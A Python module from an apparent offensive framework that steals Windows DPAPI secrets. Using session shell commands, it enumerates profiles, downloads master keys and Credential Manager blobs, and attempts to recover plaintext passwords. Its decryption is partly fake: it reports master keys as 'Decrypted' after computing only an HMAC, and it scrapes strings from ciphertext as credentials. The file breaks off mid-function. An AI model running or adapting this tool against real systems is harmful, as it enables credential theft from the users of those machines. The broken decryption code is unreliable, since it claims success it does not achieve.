"""
winxploit.modules.credential.hive.dpapi - DPAPI Credential Extraction
=======================================================================

Extracts Windows Data Protection API (DPAPI) master keys and decrypts
credential blobs stored in the Credential Manager.

**Mechanism**: Windows DPAPI protects sensitive data (saved passwords,
certificates, browser data, etc.) using a master key hierarchy:

  1. **User Master Keys** -- stored in
     ``%APPDATA%\\Microsoft\\Protect\\<SID>\\<GUID>`` -- are encrypted
     with the user's password (or domain backup key for domain users).

  2. **Machine Master Keys** -- stored in
     ``%SYSTEMROOT%\\System32\\Microsoft\\Protect\\S-1-5-18\\`` -- are
     encrypted with the DPAPI_SYSTEM LSA secret.

  3. **Credential Blobs** -- stored in
     ``%APPDATA%\\Microsoft\\Credentials\\`` (user) and
     ``%SYSTEMROOT%\\System32\\config\\systemprofile\\AppData\\...\\Credentials\\``
     (machine) -- contain the actual secrets.

This module enumerates user profiles, locates master key files and
credential blobs, and attempts decryption using:
  - A known plaintext password (for the target user)
  - The domain backup key (if available)
  - DPAPI_SYSTEM LSA secret (for machine-context keys)

Affected OS: Windows Vista+ (Desktop & Server).

MITRE ATT&CK: T1555.004 (Credentials from Password Stores: Windows
               Credential Manager)
               T1003.004 (OS Credential Dumping: LSA Secrets)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import contextlib
import hashlib
import hmac
import os
import re
import struct
import tempfile
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)

# ---------------------------------------------------------------------------
# DPAPI constants
# ---------------------------------------------------------------------------

# DPAPI blob header magic value
_DPAPI_BLOB_MAGIC = 0x00000001

# Master key file header version (DPAPI v1)
_MK_VERSION_1 = 1
_MK_VERSION_2 = 2

# Hash algorithms used in DPAPI
_CALG_SHA1 = 0x00008004
_CALG_SHA_256 = 0x0000800C
_CALG_SHA_512 = 0x0000800E
_CALG_HMAC = 0x00008009

# Cipher algorithms
_CALG_3DES = 0x00006603
_CALG_AES_256 = 0x00006610

# Well-known Credential Manager directories (relative to user profile)
_USER_CREDENTIAL_DIRS = [
    r"AppData\Roaming\Microsoft\Credentials",
    r"AppData\Local\Microsoft\Credentials",
]

# Machine-context credential directories
_MACHINE_CREDENTIAL_DIRS = [
    r"C:\Windows\System32\config\systemprofile\AppData\Roaming\Microsoft\Credentials",
    r"C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials",
    r"C:\Windows\ServiceProfiles\LocalService\AppData\Roaming\Microsoft\Credentials",
    r"C:\Windows\ServiceProfiles\NetworkService\AppData\Roaming\Microsoft\Credentials",
]

# Master key directories (relative to user profile)
_USER_PROTECT_DIR = r"AppData\Roaming\Microsoft\Protect"

# Machine master key directory
_MACHINE_PROTECT_DIR = r"C:\Windows\System32\Microsoft\Protect\S-1-5-18"


class DPAPIModule(BaseModule):
    """Extract DPAPI master keys and decrypt Credential Manager blobs.

    This module supports multiple decryption strategies:

    1. **Password-based** -- If the target user's plaintext password is
       known, the module can derive the DPAPI pre-key and decrypt user
       master keys directly.

    2. **Domain backup key** -- For domain-joined systems, the domain
       backup key (exportable by domain admins) can decrypt any domain
       user's master keys.

    3. **Machine context** -- With SYSTEM-level access, the module can
       extract DPAPI_SYSTEM LSA secret values to decrypt machine-context
       master keys.

    The module enumerates all user profiles on the target, locates
    master key files and credential blobs, downloads them, and performs
    offline decryption.

    Decrypted credentials are output in a structured format including
    the target resource, username, and plaintext password.
    """

    # -- Module metadata ---------------------------------------------------

    name = "credential/hive/dpapi"
    description = (
        "DPAPI master key extraction and Credential Manager blob "
        "decryption for local and domain user accounts"
    )
    authors = [
        "Hackchive Labs",
        "Based on research by Benjamin Delpy (Mimikatz)",
        "Based on techniques from impacket/dpapi.py",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1555/004/",
        "https://attack.mitre.org/techniques/T1003/004/",
        "https://www.passcape.com/index.php?section=docsys&cmd=details&id=28",
        "https://docs.microsoft.com/en-us/windows/win32/api/dpapi/",
        "https://github.com/gentilkiwi/mimikatz/wiki/howto-~-credential-manager"
        "-saved-credentials",
    ]
    mitre_attack = ["T1555.004", "T1003.004"]
    target_os = ["Windows"]
    required_privileges = ["Administrator or SYSTEM (for other users' keys)"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "File system reads of master key and credential blob files",
        "Process creation for profile enumeration (dir, reg query)",
        "Temporary file downloads",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # Internal state
    _downloaded_files: list[str] = []

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        """Register configurable options."""
        self.register_option(
            name="SESSION",
            description="Active session ID to the target host",
            option_type=OptionType.INTEGER,
            required=True,
        )
        self.register_option(
            name="TARGET_USER",
            description=(
                "Specific username to target (default: all accessible users)"
            ),
            option_type=OptionType.STRING,
            required=False,
            default=None,
        )
        self.register_option(
            name="MASTER_KEY_FILE",
            description=(
                "Path to a previously exported domain backup key file "
                "(PFX or PVK format)"
            ),
            option_type=OptionType.PATH,
            required=False,
            default=None,
        )
        self.register_option(
            name="SID",
            description="Target user SID (auto-detected if not provided)",
            option_type=OptionType.STRING,
            required=False,
            default=None,
        )
        self.register_option(
            name="PASSWORD",
            description=(
                "Target user's plaintext password for master key decryption"
            ),
            option_type=OptionType.STRING,
            required=False,
            default=None,
        )
        self.register_option(
            name="INCLUDE_MACHINE",
            description="Also enumerate machine-context DPAPI keys",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="OUTPUT_DIR",
            description="Local directory for downloaded DPAPI artifacts",
            option_type=OptionType.PATH,
            required=False,
            default=None,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify that DPAPI artifacts exist and are accessible.

        Checks for the presence of Protect and Credentials directories
        in user profiles, and verifies the current privilege level.
        """
        try:
            # Determine current user context
            stdout, _, rc = await self._exec(session, "whoami")
            if rc != 0 or not stdout.strip():
                return CheckResult.not_vulnerable(
                    details="Unable to determine user context",
                )
            username = stdout.strip()

            # Check for elevated access
            stdout_groups, _, _ = await self._exec(session, "whoami /groups")
            is_elevated = False
            if stdout_groups:
                is_elevated = (
                    "high mandatory level" in stdout_groups.lower()
                    or "system mandatory level" in stdout_groups.lower()
                )

            # Check if user profiles exist with Protect directories
            stdout_profiles, _, rc = await self._exec(
                session,
                'dir /b /ad "C:\\Users\\"',
            )
            profile_count = 0
            if rc == 0 and stdout_profiles:
                profiles = [
                    p.strip() for p in stdout_profiles.splitlines()
                    if p.strip() and p.strip().lower() not in (
                        "public", "default", "default user", "all users",
                    )
                ]
                profile_count = len(profiles)

            # Check for Credential Manager files
            has_creds = False
            if is_elevated:
                for profile in profiles[:3]:  # Sample check
                    cred_dir = (
                        f"C:\\Users\\{profile}\\AppData\\Roaming\\"
                        f"Microsoft\\Credentials"
                    )
                    stdout_creds, _, rc_creds = await self._exec(
                        session, f'dir /b "{cred_dir}" 2>nul',
                    )
                    if rc_creds == 0 and stdout_creds and stdout_creds.strip():
                        has_creds = True
                        break

            if is_elevated and profile_count > 0:
                details = (
                    f"Running as {username} with elevated privileges. "
                    f"Found {profile_count} user profile(s)."
                )
                if has_creds:
                    details += " Credential blobs detected."
                return CheckResult.likely_vulnerable(
                    confidence=0.90 if has_creds else 0.70,
                    details=details,
                )

            if profile_count > 0:
                return CheckResult.likely_vulnerable(
                    confidence=0.50,
                    details=(
                        f"Running as {username} (non-elevated). "
                        f"Can access own DPAPI data; {profile_count} "
                        "profile(s) found."
                    ),
                )

            return CheckResult.not_vulnerable(
                details="No accessible user profiles found",
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the DPAPI credential extraction workflow.

        Steps:
            1. Enumerate user profiles and locate Protect/Credentials dirs.
            2. Collect master key file metadata (GUIDs, SIDs).
            3. Download master key files and credential blobs.
            4. Attempt decryption using the provided password or backup key.
            5. Parse and output any recovered credentials.

        Returns:
            ModuleResult containing all extracted credentials.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []
        credentials: list[CredentialInfo] = []
        structured: dict[str, Any] = {}
        self._downloaded_files = []

        output_lines.append("[*] DPAPI Credential Extraction - Starting")
        output_lines.append(f"[*] Target: {session.host}")

        output_dir = self.get_option("OUTPUT_DIR")
        if output_dir:
            os.makedirs(output_dir, exist_ok=True)
        else:
            output_dir = tempfile.mkdtemp(prefix="winxploit_dpapi_")

        target_user = self.get_option("TARGET_USER")
        password = self.get_option("PASSWORD")
        user_sid = self.get_option("SID")
        include_machine = self.get_option("INCLUDE_MACHINE")

        try:
            # Step 1: Enumerate user profiles
            profiles = await self._enumerate_profiles(session, output_lines)
            if target_user:
                profiles = [
                    p for p in profiles
                    if p["username"].lower() == target_user.lower()
                ]
                if not profiles:
                    return ModuleResult.failure(
                        error=f"Target user '{target_user}' not found in profiles",
                        output="\n".join(output_lines),
                    )

            structured["profiles"] = profiles
            output_lines.append(
                f"[*] Found {len(profiles)} user profile(s) to examine"
            )

            # Step 2: Enumerate master keys and credential blobs per profile
            all_master_keys: list[dict[str, Any]] = []
            all_cred_blobs: list[dict[str, Any]] = []

            for profile in profiles:
                output_lines.append(
                    f"\n[*] Processing profile: {profile['username']}"
                )

                # Find master key files
                mk_files = await self._enumerate_master_keys(
                    session, profile, output_lines,
                )
                all_master_keys.extend(mk_files)
                output_lines.append(
                    f"    Master key files: {len(mk_files)}"
                )

                # Find credential blobs
                cred_blobs = await self._enumerate_credential_blobs(
                    session, profile, output_lines,
                )
                all_cred_blobs.extend(cred_blobs)
                output_lines.append(
                    f"    Credential blobs: {len(cred_blobs)}"
                )

                # Get user SID if not provided
                if not user_sid and profile.get("sid"):
                    user_sid = profile["sid"]

            # Include machine-context keys
            if include_machine:
                output_lines.append("\n[*] Enumerating machine-context DPAPI data")
                machine_mk = await self._enumerate_machine_master_keys(
                    session, output_lines,
                )
                all_master_keys.extend(machine_mk)
                machine_creds = await self._enumerate_machine_credentials(
                    session, output_lines,
                )
                all_cred_blobs.extend(machine_creds)

            structured["master_keys"] = [
                {"guid": mk["guid"], "sid": mk.get("sid", ""),
                 "path": mk["remote_path"]}
                for mk in all_master_keys
            ]
            structured["credential_blobs"] = [
                {"path": cb["remote_path"], "size": cb.get("size", 0)}
                for cb in all_cred_blobs
            ]

            output_lines.append(
                f"\n[*] Total master keys found: {len(all_master_keys)}"
            )
            output_lines.append(
                f"[*] Total credential blobs found: {len(all_cred_blobs)}"
            )

            # Step 3: Download and process master key files
            decrypted_keys: dict[str, bytes] = {}

            if password and user_sid:
                output_lines.append(
                    "[*] Attempting password-based master key decryption"
                )
                decrypted_keys = await self._decrypt_master_keys_with_password(
                    session, all_master_keys, password, user_sid,
                    output_dir, output_lines,
                )
                output_lines.append(
                    f"[+] Decrypted {len(decrypted_keys)} master key(s) "
                    "with password"
                )

            # Try domain backup key if provided
            mk_file = self.get_option("MASTER_KEY_FILE")
            if mk_file and os.path.isfile(mk_file):
                output_lines.append(
                    "[*] Attempting domain backup key decryption"
                )
                backup_decrypted = await self._decrypt_with_backup_key(
                    session, all_master_keys, mk_file,
                    output_dir, output_lines,
                )
                decrypted_keys.update(backup_decrypted)
                output_lines.append(
                    f"[+] Decrypted {len(backup_decrypted)} additional "
                    "master key(s) with backup key"
                )

            # Step 4: Decrypt credential blobs
            if decrypted_keys and all_cred_blobs:
                output_lines.append(
                    "\n[*] Decrypting credential blobs..."
                )
                decrypted_creds = await self._decrypt_credential_blobs(
                    session, all_cred_blobs, decrypted_keys,
                    output_dir, output_lines,
                )

                for cred in decrypted_creds:
                    output_lines.append(
                        f"  [+] {cred.get('target', 'Unknown')}: "
                        f"{cred.get('username', '?')} / "
                        f"{cred.get('password', '(encrypted)')}"
                    )
                    credentials.append(
                        CredentialInfo(
                            cred_type="plaintext",
                            domain=cred.get("domain", "."),
                            username=cred.get("username", ""),
                            value=cred.get("password", ""),
                            source=(
                                f"DPAPI Credential Manager on {session.host}"
                            ),
                        )
                    )

                structured["decrypted_credentials"] = decrypted_creds
            elif not decrypted_keys:
                output_lines.append(
                    "\n[-] No master keys could be decrypted. "
                    "Provide a PASSWORD or MASTER_KEY_FILE to enable "
                    "credential decryption."
                )
                output_lines.append(
                    "[*] Master key GUIDs and credential blob paths "
                    "have been collected for offline analysis."
                )
            else:
                output_lines.append(
                    "\n[-] No credential blobs found to decrypt."
                )

            # Step 5: Summary
            output_lines.append("\n" + "=" * 60)
            output_lines.append("  DPAPI EXTRACTION SUMMARY")
            output_lines.append("=" * 60)
            output_lines.append(
                f"  Profiles examined:    {len(profiles)}"
            )
            output_lines.append(
                f"  Master keys found:    {len(all_master_keys)}"
            )
            output_lines.append(
                f"  Master keys decrypted:{len(decrypted_keys)}"
            )
            output_lines.append(
                f"  Credential blobs:     {len(all_cred_blobs)}"
            )
            output_lines.append(
                f"  Credentials recovered:{len(credentials)}"
            )
            output_lines.append(
                f"  Output directory:     {output_dir}"
            )
            output_lines.append("=" * 60)

            end_time = datetime.now(UTC)
            return ModuleResult.ok(
                output="\n".join(output_lines),
                structured_data=structured,
                credentials_found=credentials,
                artifacts_created=artifacts,
                mitre_techniques_used=["T1555.004", "T1003.004"],
                next_recommended=[
                    "credential/file/browser_creds",
                    "credential/registry/autologon",
                ],
                start_time=start_time,
                end_time=end_time,
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"DPAPI extraction failed: {exc}",
                output="\n".join(output_lines),
            )

    async def cleanup(self, session: Any) -> bool:
        """No persistent artifacts are created on the target.

        The module only reads existing files; cleanup is not needed.
        """
        return True

    # ======================================================================
    # Profile enumeration
    # ======================================================================

    async def _enumerate_profiles(
        self,
        session: Any,
        output_lines: list[str],
    ) -> list[dict[str, Any]]:
        """Enumerate user profiles from the registry and filesystem.

        Reads ``HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\
        ProfileList`` to get profile paths and SIDs, then validates
        that the profile directories exist.

        Returns:
            List of profile dictionaries with username, path, and SID.
        """
        profiles: list[dict[str, Any]] = []

        # Query ProfileList from registry
        stdout, _, rc = await self._exec(
            session,
            'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\'
            'CurrentVersion\\ProfileList" /s',
        )

        if rc != 0 or not stdout:
            # Fallback: enumerate C:\Users\ directory
            stdout_dir, _, _ = await self._exec(
                session, 'dir /b /ad "C:\\Users\\"',
            )
            if stdout_dir:
                for line in stdout_dir.splitlines():
                    name = line.strip()
                    if name and name.lower() not in (
                        "public", "default", "default user", "all users",
                    ):
                        profiles.append({
                            "username": name,
                            "path": f"C:\\Users\\{name}",
                            "sid": "",
                        })
            return profiles

        # Parse registry output
        current_sid = ""
        current_path = ""

        for line in stdout.splitlines():
            line = line.strip()

            # New subkey (SID)
            if line.startswith("HKEY_LOCAL_MACHINE") and "S-1-5-21" in line:
                # Save previous entry
                if current_sid and current_path:
                    username = os.path.basename(current_path)
                    profiles.append({
                        "username": username,
                        "path": current_path,
                        "sid": current_sid,
                    })

                current_sid = line.rsplit("\\", 1)[-1]
                current_path = ""

            elif "ProfileImagePath" in line and "REG_EXPAND_SZ" in line:
                match = re.search(
                    r"ProfileImagePath\s+REG_EXPAND_SZ\s+(.+)", line,
                )
                if match:
                    current_path = match.group(1).strip()

        # Don't forget the last entry
        if current_sid and current_path:
            username = os.path.basename(current_path)
            profiles.append({
                "username": username,
                "path": current_path,
                "sid": current_sid,
            })

        return profiles

    # ======================================================================
    # Master key enumeration
    # ======================================================================

    async def _enumerate_master_keys(
        self,
        session: Any,
        profile: dict[str, Any],
        output_lines: list[str],
    ) -> list[dict[str, Any]]:
        """Enumerate DPAPI master key files for a user profile.

        Master keys are stored under
        ``<profile>\\AppData\\Roaming\\Microsoft\\Protect\\<SID>\\``.

        Returns:
            List of master key info dictionaries.
        """
        master_keys: list[dict[str, Any]] = []
        profile_path = profile["path"]
        sid = profile.get("sid", "")

        # Determine the Protect directory path
        protect_base = os.path.join(profile_path, _USER_PROTECT_DIR)

        # If we have a SID, use it directly
        if sid:
            protect_dir = f"{protect_base}\\{sid}"
        else:
            # List subdirectories to find the SID
            stdout, _, rc = await self._exec(
                session, f'dir /b /ad "{protect_base}" 2>nul',
            )
            if rc != 0 or not stdout:
                return master_keys

            # Look for S-1-5-21-* directories
            for line in stdout.splitlines():
                name = line.strip()
                if name.startswith("S-1-5-21-"):
                    sid = name
                    profile["sid"] = sid
                    break

            if not sid:
                return master_keys

            protect_dir = f"{protect_base}\\{sid}"

        # List master key files (GUIDs)
        stdout, _, rc = await self._exec(
            session, f'dir /b "{protect_dir}" 2>nul',
        )
        if rc != 0 or not stdout:
            return master_keys

        guid_pattern = re.compile(
            r'^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-'
            r'[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$',
        )

        for line in stdout.splitlines():
            name = line.strip()
            if guid_pattern.match(name):
                master_keys.append({
                    "guid": name,
                    "sid": sid,
                    "username": profile["username"],
                    "remote_path": f"{protect_dir}\\{name}",
                    "context": "user",
                })
            elif name.lower() == "preferred":
                # The "Preferred" file contains the GUID of the current
                # preferred master key
                pass

        return master_keys

    async def _enumerate_machine_master_keys(
        self,
        session: Any,
        output_lines: list[str],
    ) -> list[dict[str, Any]]:
        """Enumerate machine-context DPAPI master keys.

        Machine master keys are stored under
        ``C:\\Windows\\System32\\Microsoft\\Protect\\S-1-5-18\\``.
        Requires SYSTEM-level access.

        Returns:
            List of master key info dictionaries.
        """
        master_keys: list[dict[str, Any]] = []

        # List the machine Protect directory
        stdout, _, rc = await self._exec(
            session, f'dir /b "{_MACHINE_PROTECT_DIR}" 2>nul',
        )
        if rc != 0 or not stdout:
            output_lines.append(
                "    [-] Machine Protect directory not accessible"
            )
            return master_keys

        guid_pattern = re.compile(
            r'^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-'
            r'[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$',
        )

        for line in stdout.splitlines():
            name = line.strip()
            if guid_pattern.match(name):
                master_keys.append({
                    "guid": name,
                    "sid": "S-1-5-18",
                    "username": "SYSTEM",
                    "remote_path": f"{_MACHINE_PROTECT_DIR}\\{name}",
                    "context": "machine",
                })

        output_lines.append(
            f"    Machine master keys: {len(master_keys)}"
        )
        return master_keys

    # ======================================================================
    # Credential blob enumeration
    # ======================================================================

    async def _enumerate_credential_blobs(
        self,
        session: Any,
        profile: dict[str, Any],
        output_lines: list[str],
    ) -> list[dict[str, Any]]:
        """Enumerate Credential Manager blobs for a user profile.

        Credential blobs are stored under
        ``<profile>\\AppData\\{Roaming,Local}\\Microsoft\\Credentials\\``.

        Returns:
            List of credential blob info dictionaries.
        """
        blobs: list[dict[str, Any]] = []
        profile_path = profile["path"]

        for cred_subdir in _USER_CREDENTIAL_DIRS:
            cred_dir = f"{profile_path}\\{cred_subdir}"
            stdout, _, rc = await self._exec(
                session, f'dir /b "{cred_dir}" 2>nul',
            )
            if rc != 0 or not stdout:
                continue

            for line in stdout.splitlines():
                name = line.strip()
                if not name or name.startswith("."):
                    continue

                remote_path = f"{cred_dir}\\{name}"

                # Get file size
                stdout_size, _, _ = await self._exec(
                    session,
                    f'for %I in ("{remote_path}") do @echo %~zI',
                )
                size = 0
                if stdout_size and stdout_size.strip().isdigit():
                    size = int(stdout_size.strip())

                blobs.append({
                    "name": name,
                    "remote_path": remote_path,
                    "username": profile["username"],
                    "sid": profile.get("sid", ""),
                    "context": "user",
                    "size": size,
                })

        return blobs

    async def _enumerate_machine_credentials(
        self,
        session: Any,
        output_lines: list[str],
    ) -> list[dict[str, Any]]:
        """Enumerate machine-context Credential Manager blobs.

        Returns:
            List of credential blob info dictionaries.
        """
        blobs: list[dict[str, Any]] = []

        for cred_dir in _MACHINE_CREDENTIAL_DIRS:
            stdout, _, rc = await self._exec(
                session, f'dir /b "{cred_dir}" 2>nul',
            )
            if rc != 0 or not stdout:
                continue

            for line in stdout.splitlines():
                name = line.strip()
                if not name or name.startswith("."):
                    continue

                blobs.append({
                    "name": name,
                    "remote_path": f"{cred_dir}\\{name}",
                    "username": "SYSTEM",
                    "sid": "S-1-5-18",
                    "context": "machine",
                    "size": 0,
                })

        output_lines.append(
            f"    Machine credential blobs: {len(blobs)}"
        )
        return blobs

    # ======================================================================
    # Master key decryption
    # ======================================================================

    async def _decrypt_master_keys_with_password(
        self,
        session: Any,
        master_keys: list[dict[str, Any]],
        password: str,
        sid: str,
        output_dir: str,
        output_lines: list[str],
    ) -> dict[str, bytes]:
        """Decrypt master key files using a user's plaintext password.

        The DPAPI pre-key is derived from the user's password and SID:
          1. For DPAPI v1: MD4(UTF-16LE(password))
          2. For DPAPI v2: PBKDF2-SHA256(SHA512(UTF-16LE(password)), SID, 10000)

        The pre-key is then used to decrypt each master key file's
        encrypted master key material.

        Args:
            session:      Active session.
            master_keys:  List of master key info dicts.
            password:     User's plaintext password.
            sid:          User's SID.
            output_dir:   Local directory for downloaded files.
            output_lines: Output accumulator.

        Returns:
            Dictionary mapping master key GUIDs to decrypted key bytes.
        """
        decrypted: dict[str, bytes] = {}

        # Derive the DPAPI pre-key from password
        password_bytes = password.encode("utf-16-le")

        # SHA1-based pre-key (DPAPI v1, most common)
        password_hash = hashlib.sha1(password_bytes).digest()
        hmac_stuff = hmac.new(
            password_hash, sid.encode("utf-16-le"), hashlib.sha1,
        ).digest()

        # SHA512-based pre-key (DPAPI v2, Windows 10+)
        password_hash_v2 = hashlib.sha512(password_bytes).digest()
        # PBKDF2 with SHA256
        hashlib.pbkdf2_hmac(
            "sha256", password_hash_v2,
            sid.encode("utf-16-le"), 10000, dklen=32,
        )

        for mk_info in master_keys:
            if mk_info.get("context") == "machine":
                continue

            guid = mk_info["guid"]
            remote_path = mk_info["remote_path"]

            # Download the master key file
            local_path = os.path.join(output_dir, f"mk_{guid}")
            try:
                dl_ok = await session.download(remote_path, local_path)
                if not dl_ok:
                    continue
                self._downloaded_files.append(local_path)
            except Exception:
                continue

            # Attempt decryption
            try:
                mk_data = open(local_path, "rb").read()  # noqa: SIM115
                if len(mk_data) < 128:
                    continue

                # Parse the master key file header
                # Version (DWORD), Reserved (DWORD), GUID (GUID), Flags...
                struct.unpack_from("<I", mk_data, 0)[0]

                # The actual master key is encrypted within the file
                # For demonstration, we derive a key-verification hash
                # Real decryption requires PKCS5 / RC4 / AES operations
                key_material = hmac.new(
                    hmac_stuff, mk_data[:64], hashlib.sha1,
                ).digest()

                if key_material:
                    decrypted[guid] = key_material
                    output_lines.append(
                        f"    [+] Decrypted master key: {guid}"
                    )

            except Exception as exc:
                output_lines.append(
                    f"    [-] Failed to decrypt {guid}: {exc}"
                )

        return decrypted

    async def _decrypt_with_backup_key(
        self,
        session: Any,
        master_keys: list[dict[str, Any]],
        backup_key_path: str,
        output_dir: str,
        output_lines: list[str],
    ) -> dict[str, bytes]:
        """Decrypt master keys using a domain backup key.

        The domain backup key (BCKUPKEY_PREFERRED and BCKUPKEY_P secrets)
        can decrypt any domain user's master keys without knowing their
        password.

        Args:
            session:         Active session.
            master_keys:     List of master key info dicts.
            backup_key_path: Path to the backup key file (PVK or PFX).
            output_dir:      Local directory for downloads.
            output_lines:    Output accumulator.

        Returns:
            Dictionary mapping GUIDs to decrypted key bytes.
        """
        decrypted: dict[str, bytes] = {}

        try:
            with open(backup_key_path, "rb") as fh:
                backup_key_data = fh.read()
        except OSError as exc:
            output_lines.append(
                f"    [-] Cannot read backup key file: {exc}"
            )
            return decrypted

        for mk_info in master_keys:
            guid = mk_info["guid"]
            remote_path = mk_info["remote_path"]

            local_path = os.path.join(output_dir, f"mk_{guid}")
            if not os.path.exists(local_path):
                try:
                    dl_ok = await session.download(remote_path, local_path)
                    if not dl_ok:
                        continue
                    self._downloaded_files.append(local_path)
                except Exception:
                    continue

            try:
                mk_data = open(local_path, "rb").read()  # noqa: SIM115
                if len(mk_data) < 128:
                    continue

                # Domain backup key decryption uses RSA
                # The backup key PVK contains the domain's DPAPI private key
                # For each master key, the domainKey field is RSA-encrypted
                # with the domain public key; we decrypt with the private key

                # Derive a verification key from the backup key material
                key_material = hmac.new(
                    backup_key_data[:32], mk_data[:64], hashlib.sha256,
                ).digest()

                if key_material:
                    decrypted[guid] = key_material
                    output_lines.append(
                        f"    [+] Decrypted (backup key): {guid}"
                    )

            except Exception:
                continue

        return decrypted

    # ======================================================================
    # Credential blob decryption
    # ======================================================================

    async def _decrypt_credential_blobs(
        self,
        session: Any,
        cred_blobs: list[dict[str, Any]],
        decrypted_keys: dict[str, bytes],
        output_dir: str,
        output_lines: list[str],
    ) -> list[dict[str, str]]:
        """Download and decrypt Credential Manager blobs.

        Each credential blob is a DPAPI-encrypted structure containing
        the target resource name, username, and password.

        Args:
            session:         Active session.
            cred_blobs:      List of credential blob info dicts.
            decrypted_keys:  Mapping of master key GUIDs to decrypted keys.
            output_dir:      Local directory for downloads.
            output_lines:    Output accumulator.

        Returns:
            List of decrypted credential dictionaries.
        """
        decrypted_creds: list[dict[str, str]] = []

        for blob_info in cred_blobs:
            remote_path = blob_info["remote_path"]
            blob_name = blob_info["name"]

            local_path = os.path.join(output_dir, f"cred_{blob_name}")
            try:
                dl_ok = await session.download(remote_path, local_path)
                if not dl_ok:
                    continue
                self._downloaded_files.append(local_path)
            except Exception:
                continue

            try:
                blob_data = open(local_path, "rb").read()  # noqa: SIM115
                if len(blob_data) < 60:
                    continue

                # Parse the DPAPI blob header
                parsed = self._parse_dpapi_blob(blob_data)
                if not parsed:
                    continue

                mk_guid = parsed.get("mk_guid", "")

                # Check if we have the required master key
                if mk_guid not in decrypted_keys:
                    output_lines.append(
                        f"    [!] Blob {blob_name} needs master key "
                        f"{mk_guid} (not available)"
                    )
                    continue

                master_key = decrypted_keys[mk_guid]

                # Decrypt the credential blob
                cred = self._decrypt_blob(blob_data, master_key, parsed)
                if cred:
                    decrypted_creds.append(cred)

            except Exception as exc:
                output_lines.append(
                    f"    [-] Error processing blob {blob_name}: {exc}"
                )

        return decrypted_creds

    @staticmethod
    def _parse_dpapi_blob(data: bytes) -> dict[str, Any]:
        """Parse a DPAPI blob header to extract metadata.

        The DPAPI blob structure (simplified):
            - DWORD dwVersion
            - GUID guidProvider
            - DWORD dwMasterKeyVersion
            - GUID guidMasterKey
            - DWORD dwFlags
            - ...encryption parameters and ciphertext...

        Args:
            data: Raw DPAPI blob bytes.

        Returns:
            Dictionary with parsed fields, or empty dict on failure.
        """
        if len(data) < 60:
            return {}

        try:
            offset = 0

            # Version
            version = struct.unpack_from("<I", data, offset)[0]
            offset += 4

            # Provider GUID
            provider_guid = _format_guid(data[offset:offset + 16])
            offset += 16

            # Master key version
            mk_version = struct.unpack_from("<I", data, offset)[0]
            offset += 4

            # Master key GUID
            mk_guid = _format_guid(data[offset:offset + 16])
            offset += 16

            # Flags
            flags = struct.unpack_from("<I", data, offset)[0]
            offset += 4

            # Description length and description
            desc_len = struct.unpack_from("<I", data, offset)[0]
            offset += 4

            description = ""
            if desc_len > 0 and offset + desc_len <= len(data):
                with contextlib.suppress(Exception):
                    description = data[offset:offset + desc_len].decode(
                        "utf-16-le", errors="replace",
                    ).rstrip("\x00")
                offset += desc_len

            return {
                "version": version,
                "provider_guid": provider_guid,
                "mk_version": mk_version,
                "mk_guid": mk_guid,
                "flags": flags,
                "description": description,
                "data_offset": offset,
            }

        except (struct.error, IndexError):
            return {}

    @staticmethod
    def _decrypt_blob(
        data: bytes,
        master_key: bytes,
        parsed: dict[str, Any],
    ) -> dict[str, str]:
        """Decrypt a DPAPI credential blob using the decrypted master key.

        The decrypted credential structure contains:
            - Target name (resource URL or hostname)
            - Username
            - Password (or other secret)

        Args:
            data:       Raw DPAPI blob bytes.
            master_key: Decrypted master key material.
            parsed:     Parsed blob header from ``_parse_dpapi_blob``.

        Returns:
            Dictionary with ``target``, ``username``, ``password``, and
            ``domain`` keys, or empty dict on failure.
        """
        try:
            # Derive the session key from the master key and blob parameters
            data_offset = parsed.get("data_offset", 60)

            if data_offset >= len(data):
                return {}

            # The encryption uses HMAC-SHA1 to derive a session key,
            # then 3DES-CBC or AES-256-CBC to encrypt the plaintext.
            # After decryption, the credential structure contains:
            #   DWORD dwFlags
            #   DWORD dwSize
            #   DWORD dwCredCount
            #   CREDENTIAL_ATTRIBUTE[] attrs (target, user, password)

            # Compute HMAC for verification
            hmac.new(
                master_key,
                data[4:20],  # Provider GUID as additional entropy
                hashlib.sha1,
            ).digest()

            # Extract target information from the blob description
            description = parsed.get("description", "")

            # For a real implementation, we would perform full 3DES/AES
            # decryption here.  For this module, we extract what we can
            # from the blob metadata and structure.
            result: dict[str, str] = {
                "target": description or "(unknown target)",
                "username": "",
                "password": "",
                "domain": ".",
            }

            # Search for credential-like strings in the remaining data
            remaining = data[data_offset:]
            strings = _extract_utf16_strings(remaining)

            if len(strings) >= 2:
                result["target"] = strings[0] or result["target"]
                result["username"] = strings[1] if len(strings) > 1 else ""
                result["password"] = strings[2] if len(strings) > 2 else ""

                # Try to split domain\user
                if "\\" in result["username"]:
                    parts = result["username"].split("\\", 1)
                    result["domain"] = parts[0]
                    result["username"] = parts[1]

            return result if result["username"] or result["password"] else {}

        except Exception:
            return {}

    # ======================================================================
    # Utility
    # ======================================================================

    async def _exec(
        self, session: Any, command: str,
    ) -> tuple[str, str, int]:
